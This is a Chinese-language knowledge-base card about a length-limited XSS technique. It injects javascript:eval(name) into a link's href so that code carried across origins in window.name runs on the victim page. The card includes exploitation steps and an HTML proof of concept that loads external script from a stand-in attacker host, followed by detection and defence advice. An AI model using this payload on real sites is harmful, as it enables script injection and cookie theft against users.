---
id: web-generic-xss-length-limit-href-js-uri-eval-name
title: '长度受限的 href javascript: 链接用 eval(name)：借 window.name 跨源携带外部 JS 加载代码（21 字符）'
type: scenario
domain: web
path: web/generic/xss
technique: length-limit-href-javascript-uri-eval-name
tags:
- xss
- length-limit
- javascript-uri
- window-name
- eval
- payload-construction
- dom-xss
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1392
  verified_at: '2026-12-19T19:09:48+08:00'
  notes: '已对照原文与截图核对：href 属性 32 字符限制下 javascript:eval(name) 恰 21 字符（原文 .length==21），window.name 跨源携带完整 JS、攻击页先赋值 name 再 open(victimUrl,_self) 导航，与原文 POC 及 img/01 一致。dedup 复跑除自身外最高为既有 verified 卡 web-generic-xss-iframe-name-eval-name-length-limit（cos 0.9347，related），其注入点在 script 块内（10 字符上限）并借 iframe name 属性，本卡为 href javascript: URI（21 字符、需点击）以攻击页脚本写 window.name，场景与载体不同，属并列卡不合并。无来源 URL/文章 ID/比赛名泄漏。未实机验证。'
url: /docs/web/generic/xss/web-generic-xss-length-limit-href-js-uri-eval-name/
draft: false
kb_aliases:
- javascript:eval(name)
- href 属性长度限制 XSS
- window.name 携带 payload
- 32 字符 XSS payload
- javascript 伪协议 eval(name)
- window.name 跨域保留
---

## 一句话结论

当用户输入被放进 `<a href="<INJECTION>">Click</a>` 这类链接属性、可用长度只有约 32 字符时，只注入 `javascript:eval(name)`（21 字符）即可：`name` 就是当前窗口的 `window.name`，攻击者页面可把任意长度的 JS 代码写进 `window.name` 并跨源带到目标页，受害者点击链接后浏览器在目标源内执行 `eval(name)`，等价执行攻击者的整段代码（例如动态插入 `<script src=//攻击者域名>` 加载外部 JS）。

## 原理

- **注入上下文是 href 属性的 javascript: 伪协议**：点击后浏览器把 `javascript:` 后面内容按 JS 求值，执行上下文为页面自身源，可读 DOM、Cookie（非 HttpOnly）、发起同源请求。
- **`name` 是 `window.name` 的全局引用**：`window.name` 是浏览上下文（窗口/标签页）的名字，任何源的页面脚本都可读写；窗口导航到另一源之后该值仍保留（不受同源策略清除、也不是 Cookie 那样按域隔离），因此是天然的跨源载荷通道。
- **长度账**：`javascript:eval(name)` 共 21 个字符，在 32 字符预算内；真正的代码（如 `d=document;s=d.createElement('script');s.src='//attacker.example/x.js';d.body.appendChild(s)`）全部放在 `window.name` 中，不占注入点长度。
- **攻击链**：攻击者页面先执行 `name="<完整 JS>"` 赋给当前窗口，再让同一窗口导航到带注入的受害 URL（原文用 `open(victimUrl,'_self')`），受害者点击页面上的 `<a href="javascript:eval(name)">Click</a>` 即触发执行。
- **为什么成立**：目标页的 JS 求值环境能读到未声明标识符 `name`（即 `window.name`），`eval` 把该字符串当代码执行；长度过滤器只量了直接写进注入点的 21 个字符，没量运行时从 `window.name` 读到的内容。
- **失效条件**：页面脚本覆写/清空 `window.name`；CSP 禁止 `unsafe-eval`（`eval` 被拦）；`javascript:` 被过滤或不可点击（非 href 上下文）。

## 触发条件

- 输入被原样拼入 `<a href="...">` 的属性值（可闭合引号或直接落在 href 内），后端/WAF 认为限制到约 32 字符即安全。
- `javascript:` 协议未被过滤，且需要一次用户点击（javascript: 链接本身不自动执行）。
- 页面未启用禁止 `unsafe-eval` 的 CSP；页面脚本没有覆盖/清空 `window.name`。
- 攻击者能让受害窗口的 `window.name` 被自己控制（自己先打开/导航该窗口，或诱导整窗跳转到带注入的 URL）。

## 利用步骤

1. 确认注入点位于 `<a href="...">` 且存在长度限制（如 <=32 字符），`javascript:` 与 `eval`、`name` 可用。
2. 把完整利用代码（动态创建 `<script src=//attacker.example/x.js>` 之类的全局 JS）写入攻击者页面的 `name`。
3. 攻击者页面随即用 `window.open('https://victim.example/?xss=<a href="javascript:eval(name)">Click</a>','_self')`（或等价方式）让同窗口导航到带注入的受害 URL，`window.name` 随窗口保留。
4. 诱导受害者点击目标页上的 Click 链接：`eval(name)` 在目标源执行外部 JS，完成 Cookie 读取/请求发送等后续操作。

## PoC

```html
<!-- 攻击者页面：先把完整代码写入 window.name，再导航到受害页 -->
<script>
name="d=document;s=d.createElement('script');s.src='//attacker.example/x.js';d.body.appendChild(s)";
open('https://victim.example/?xss=<a href="javascript:eval(name)">Click</a>','_self')
</script>
```

```text
注入点（21 字符）: javascript:eval(name)
```

## 变体与关联

- 页面若自身已把 `location.hash` 存进变量（如 `const hash=document.location.hash`），可用更短的变量引用替代 `name` 载体，见 [[web-generic-xss-length-limit-page-variable-hash-eval]]。
- 同一 `eval(name)` 手法在 `<script>` 注入点、10 字符上限、借 `<iframe name="...">` 携带载荷的版本见 [[web-generic-xss-iframe-name-eval-name-length-limit]]；本卡差异在于注入上下文是 HTML 属性内的 `javascript:` URI（21 字符、需点击）且用攻击页脚本写 `window.name` 后 `open(...,'_self')` 导航。
- Firefox 点击 javascript: 链接执行后会触发导航，可在末尾追加 `;q`（未定义变量抛错）中止导航，见 [[web-generic-xss-javascript-uri-percent-decode-quote-firefox-nav-halt]]。
- 长度受限场景下加载外部 JS 的其他更短入口（正则字面量 URL + `import()` / `$.getScript` / `$.get`）见 [[web-generic-xss-length-limit-regex-url-import-chromium]]、[[web-generic-xss-length-limit-regex-url-jquery-getscript]]、[[web-generic-xss-length-limit-regex-url-jquery-get-content-type]]。

## 检测与防御

- **协议白名单**：对 href/src 等 URL 属性只允许 `http:`、`https:`、相对路径，拒绝 `javascript:`；不要用长度限制充当安全边界。
- **输出编码**：按 HTML 属性上下文做实体编码并转义引号；对短输入同样检查 `javascript:`、`eval(`、`name` 等危险特征。
- **CSP**：设置 `script-src` 且不加 `unsafe-eval`，可阻断 `eval(name)` 的执行。
- **页面自卫**：若站点自身不依赖 `window.name` 跨源传值，可在脚本入口处清空/重写 `window.name`（例如 `window.name=''`）或对跨源输入做校验。
- **检测**：访问日志/请求参数中出现 `<a href="javascript:`、`javascript:eval(name)` 等特征；攻击页来源的非常规 `Referer` 后紧跟受害页请求。

